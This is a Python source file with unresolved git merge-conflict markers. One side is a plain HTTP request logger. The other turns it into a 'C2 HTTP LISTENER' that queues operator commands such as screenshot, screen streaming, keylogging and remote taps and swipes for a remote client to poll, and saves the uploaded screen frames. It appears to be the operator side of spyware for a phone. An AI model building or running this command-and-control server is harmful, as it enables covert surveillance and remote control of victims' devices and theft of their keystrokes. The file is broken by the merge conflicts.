#!/usr/bin/env python3

import json
import os
<<<<<<< HEAD
import time
import signal
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
=======
import threading
import time
from datetime import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
>>>>>>> 0f58d4c (fix 8)
from colorama import Fore, Style, init

init(autoreset=True)

HOST = "0.0.0.0"
<<<<<<< HEAD
PORT = 4444
LOG_FILE = "http_listener.log"
MAX_BODY = 1024 * 1024

request_count = 0
start_time = datetime.now().astimezone()


def banner():
    os.system("clear" if os.name != "nt" else "cls")

    print(Fore.CYAN + r"""
  ██╗  ██╗████████╗████████╗██████╗
  ██║  ██║╚══██╔══╝╚══██╔══╝██╔══██╗
  ███████║   ██║      ██║   ██████╔╝
  ██╔══██║   ██║      ██║   ██╔═══╝
  ██║  ██║   ██║      ██║   ██║
  ╚═╝  ╚═╝   ╚═╝      ╚═╝   ╚═╝

       HTTP SECURITY TEST LISTENER
    """ + Style.RESET_ALL)

    print(Fore.CYAN + "  " + "━" * 57)

    print(
        Fore.GREEN + "  SERVER STATUS  : " +
        Fore.WHITE + "ONLINE"
    )
    print(
        Fore.GREEN + "  LISTEN ADDRESS : " +
        Fore.WHITE + f"http://{HOST}:{PORT}"
    )
    print(
        Fore.GREEN + "  LOG FILE       : " +
        Fore.WHITE + LOG_FILE
    )
    print(
        Fore.GREEN + "  MAX PAYLOAD    : " +
        Fore.WHITE + "1 MB"
    )

    print(Fore.CYAN + "  " + "━" * 57)
    print(Fore.YELLOW + "  Waiting for incoming requests...")
    print()
=======
PORT = 8080
LOG_FILE = "http_listener.log"
FRAME_DIR = "frames"

request_count = 0
frame_count = 0
pending_cmd = []
cmd_lock = threading.Lock()

os.makedirs(FRAME_DIR, exist_ok=True)


def banner():
    print(Fore.CYAN + r"""
 _   _ _____ _____ ____    _     ___ ____ _____ _____ _   _
| | | |_   _|_   _|  _ \  | |   |_ _/ ___|_   _| ____| \ | |
| |_| | | |   | | | |_) | | |    | |\___ \ | | |  _| |  \| |
|  _  | | |   | | |  __/  | |___ | | ___) || | | |___| |\  |
|_| |_| |_|   |_| |_|    |_____|___|____/ |_| |_____|_| \_|

            C2 HTTP LISTENER + CLI
    """ + Style.RESET_ALL)

    print(Fore.GREEN + f"[+] Listening : http://{HOST}:{PORT}")
    print(Fore.GREEN + f"[+] Log file  : {LOG_FILE}")
    print(Fore.GREEN + f"[+] Frame dir : {FRAME_DIR}/")
    print(Fore.YELLOW + "[+] Endpoints : /log  /frame  /cmd")
    print(Fore.CYAN  + "\n[CLI] Perintah: screenshot | stream_start | stream_stop | keylog_start | keylog_stop | tap X Y | swipe X1 Y1 X2 Y2 MS\n")
>>>>>>> 0f58d4c (fix 8)


def write_log(content):
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(content + "\n")


<<<<<<< HEAD
def format_payload(data):
    try:
        parsed = json.loads(data)
        return json.dumps(
            parsed,
            indent=4,
            ensure_ascii=False
        )
    except (json.JSONDecodeError, TypeError):
        return data if data else "(Empty payload)"


def panel(title, lines):
    width = 59

    print(Fore.CYAN + "\n  ┌" + "─" * width + "┐")
    print(
        Fore.CYAN + "  │ " +
        Fore.WHITE + Style.BRIGHT +
        title.ljust(width - 1) +
        Fore.CYAN + "│"
    )
    print(Fore.CYAN + "  ├" + "─" * width + "┤")

    for line in lines:
        print(
            Fore.CYAN + "  │ " +
            Fore.WHITE + line[:width - 1].ljust(width - 1) +
            Fore.CYAN + "│"
        )

    print(Fore.CYAN + "  └" + "─" * width + "┘")


class HTTPListener(BaseHTTPRequestHandler):

    def _send_json(self, obj, status=200):
        body = json.dumps(obj).encode("utf-8")

=======
class HTTPListener(BaseHTTPRequestHandler):

    def _read_body(self):
        length = int(self.headers.get("Content-Length", 0))
        if length > 5 * 1024 * 1024:
            self.send_error(413, "Payload too large")
            return None
        return self.rfile.read(length)

    def _send_json(self, obj, status=200):
        body = json.dumps(obj).encode("utf-8")
>>>>>>> 0f58d4c (fix 8)
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

<<<<<<< HEAD
    def process_request(self):

        global request_count
        request_count += 1

        timestamp = datetime.now().astimezone()
        timestamp_str = timestamp.isoformat(timespec="seconds")

        client_ip = self.client_address[0]
        method = self.command
        path = self.path

        content_length = int(
            self.headers.get("Content-Length", 0)
        )

        if content_length < 0 or content_length > MAX_BODY:
            self.send_error(413, "Payload too large")
            return

        raw = self.rfile.read(content_length)

        data = raw.decode("utf-8", errors="replace")
        payload = format_payload(data)

        content_type = self.headers.get(
            "Content-Type", "Unknown"
        )

        user_agent = self.headers.get(
            "User-Agent", "Unknown"
        )

        method_colors = {
            "GET": Fore.GREEN,
            "POST": Fore.YELLOW,
            "PUT": Fore.BLUE,
            "PATCH": Fore.MAGENTA,
            "DELETE": Fore.RED
        }

        method_color = method_colors.get(
            method, Fore.WHITE
        )

        panel("INCOMING HTTP REQUEST", [
            f"Request ID   : #{request_count}",
            f"Timestamp    : {timestamp_str}",
            f"Source IP    : {client_ip}",
            f"Method       : {method}",
            f"Path         : {path}",
            f"Content-Type : {content_type}",
            f"Payload Size : {len(raw)} bytes"
        ])

        print(
            Fore.CYAN + "\n  METHOD     : " +
            method_color + Style.BRIGHT + method
        )

        print(
            Fore.CYAN + "  USER-AGENT : " +
            Fore.WHITE + user_agent[:150]
        )

        print(Fore.CYAN + "\n  PAYLOAD")
        print(Fore.WHITE + "  " + "-" * 57)

        for line in payload.splitlines() or ["(Empty payload)"]:
            print(Fore.WHITE + "  " + line)

        print(Fore.CYAN + "  " + "-" * 57)

        log_entry = (
            f"[{timestamp_str}]\n"
            f"Request: #{request_count}\n"
            f"Source: {client_ip}\n"
            f"Method: {method}\n"
            f"Path: {path}\n"
            f"Content-Type: {content_type}\n"
            f"User-Agent: {user_agent}\n"
            f"Payload:\n{payload}\n"
            + "=" * 65
        )

        write_log(log_entry)

        self._send_json({
            "status": "received",
            "request_id": request_count,
            "timestamp": timestamp_str
        })

        print(
            Fore.GREEN +
            f"\n  [+] RESPONSE: 200 OK | REQUEST #{request_count}"
        )
=======
    def _handle_frame(self, raw):
        global frame_count
        frame_count += 1
        ts = datetime.now().strftime("%Y%m%d_%H%M%S_%f")
        fn = os.path.join(FRAME_DIR, f"frame_{frame_count:05d}_{ts}.jpg")
        with open(fn, "wb") as f:
            f.write(raw)
        size_kb = len(raw) / 1024
        print(Fore.MAGENTA + f"\n[FRAME #{frame_count}] {fn} ({size_kb:.1f} KB)")
        write_log(f"[{datetime.now().isoformat()}] FRAME #{frame_count} {fn} ({size_kb:.1f} KB)")
        self._send_json({"status": "frame_received", "index": frame_count})

    def _handle_cmd_get(self):
        with cmd_lock:
            cmd = pending_cmd.pop(0) if pending_cmd else None
        self._send_json({"cmd": cmd})

    def _handle_cmd_post(self, raw):
        try:
            data = json.loads(raw.decode("utf-8", errors="replace"))
            cmd = data.get("cmd")
            if not cmd:
                self._send_json({"status": "error", "msg": "missing cmd"}, 400)
                return
            with cmd_lock:
                pending_cmd.append(cmd)
            print(Fore.YELLOW + f"\n[CMD QUEUED] {cmd}")
            write_log(f"[{datetime.now().isoformat()}] CMD QUEUED: {cmd}")
            self._send_json({"status": "queued", "cmd": cmd})
        except Exception as e:
            self._send_json({"status": "error", "msg": str(e)}, 400)

    def process_request(self):
        global request_count
        request_count += 1

        raw = self._read_body()
        if raw is None:
            return

        if self.path.startswith("/frame"):
            self._handle_frame(raw)
            return
        if self.path.startswith("/cmd"):
            if self.command == "GET":
                self._handle_cmd_get()
            else:
                self._handle_cmd_post(raw)
            return

        timestamp = datetime.now().astimezone().isoformat(timespec="seconds")
        client_ip = self.client_address[0]
        user_agent = self.headers.get("User-Agent", "Unknown")
        data = raw.decode("utf-8", errors="replace")

        output = [
            f"[{timestamp}]",
            f"Request #{request_count}",
            f"Client     : {client_ip}",
            f"Method     : {self.command}",
            f"Path       : {self.path}",
            f"User-Agent : {user_agent}",
            f"Content-Type: {self.headers.get('Content-Type', 'Unknown')}",
            "Payload:"
        ]

        try:
            parsed = json.loads(data)
            payload = json.dumps(parsed, indent=4, ensure_ascii=False)
        except (json.JSONDecodeError, TypeError):
            payload = data if data else "(Empty payload)"

        output.append(payload)
        separator = "=" * 65
        log_entry = "\n".join(output)

        print(Fore.CYAN + f"\n{separator}")
        print(Fore.GREEN + f"[+] REQUEST #{request_count}")
        print(Fore.WHITE + log_entry)
        print(Fore.CYAN + separator)

        write_log(log_entry + "\n" + separator)
        self._send_json({"status": "received"})
>>>>>>> 0f58d4c (fix 8)

    def do_POST(self):
        self.process_request()

    def do_GET(self):
        self.process_request()

<<<<<<< HEAD
    def do_PUT(self):
        self.process_request()

    def do_PATCH(self):
        self.process_request()

    def do_DELETE(self):
        self.process_request()

=======
>>>>>>> 0f58d4c (fix 8)
    def log_message(self, *args):
        pass


<<<<<<< HEAD
if __name__ == "__main__":

    banner()

    server = None

    try:
        server = ThreadingHTTPServer(
            (HOST, PORT),
            HTTPListener
        )

        server.serve_forever()

    except KeyboardInterrupt:
        print(
            Fore.YELLOW +
            "\n\n  [!] Listener stopped by user."
        )

    except OSError as e:
        print(
            Fore.RED +
            f"\n  [-] Server error: {e}"
        )

    finally:
        if server:
            server.server_close()

        print(
            Fore.GREEN +
            "  [+] Server closed."
        )
=======
def cli_input_loop():
    time.sleep(1.5)
    while True:
        try:
            line = input()
            cmd = line.strip()
            if not cmd:
                continue
            with cmd_lock:
                pending_cmd.append(cmd)
            print(Fore.YELLOW + f"[CMD QUEUED from CLI] {cmd}")
            write_log(f"[{datetime.now().isoformat()}] CMD QUEUED (CLI): {cmd}")
        except (EOFError, KeyboardInterrupt):
            break


if __name__ == "__main__":
    banner()

    t = threading.Thread(target=cli_input_loop, daemon=True)
    t.start()

    try:
        server = HTTPServer((HOST, PORT), HTTPListener)
        server.serve_forever()
    except KeyboardInterrupt:
        print(Fore.YELLOW + "\n\n[!] Listener stopped by user.")
    except OSError as e:
        print(Fore.RED + f"\n[-] Server error: {e}")
    finally:
        if "server" in locals():
            server.server_close()
        print(Fore.GREEN + "[+] Server closed.")
>>>>>>> 0f58d4c (fix 8)
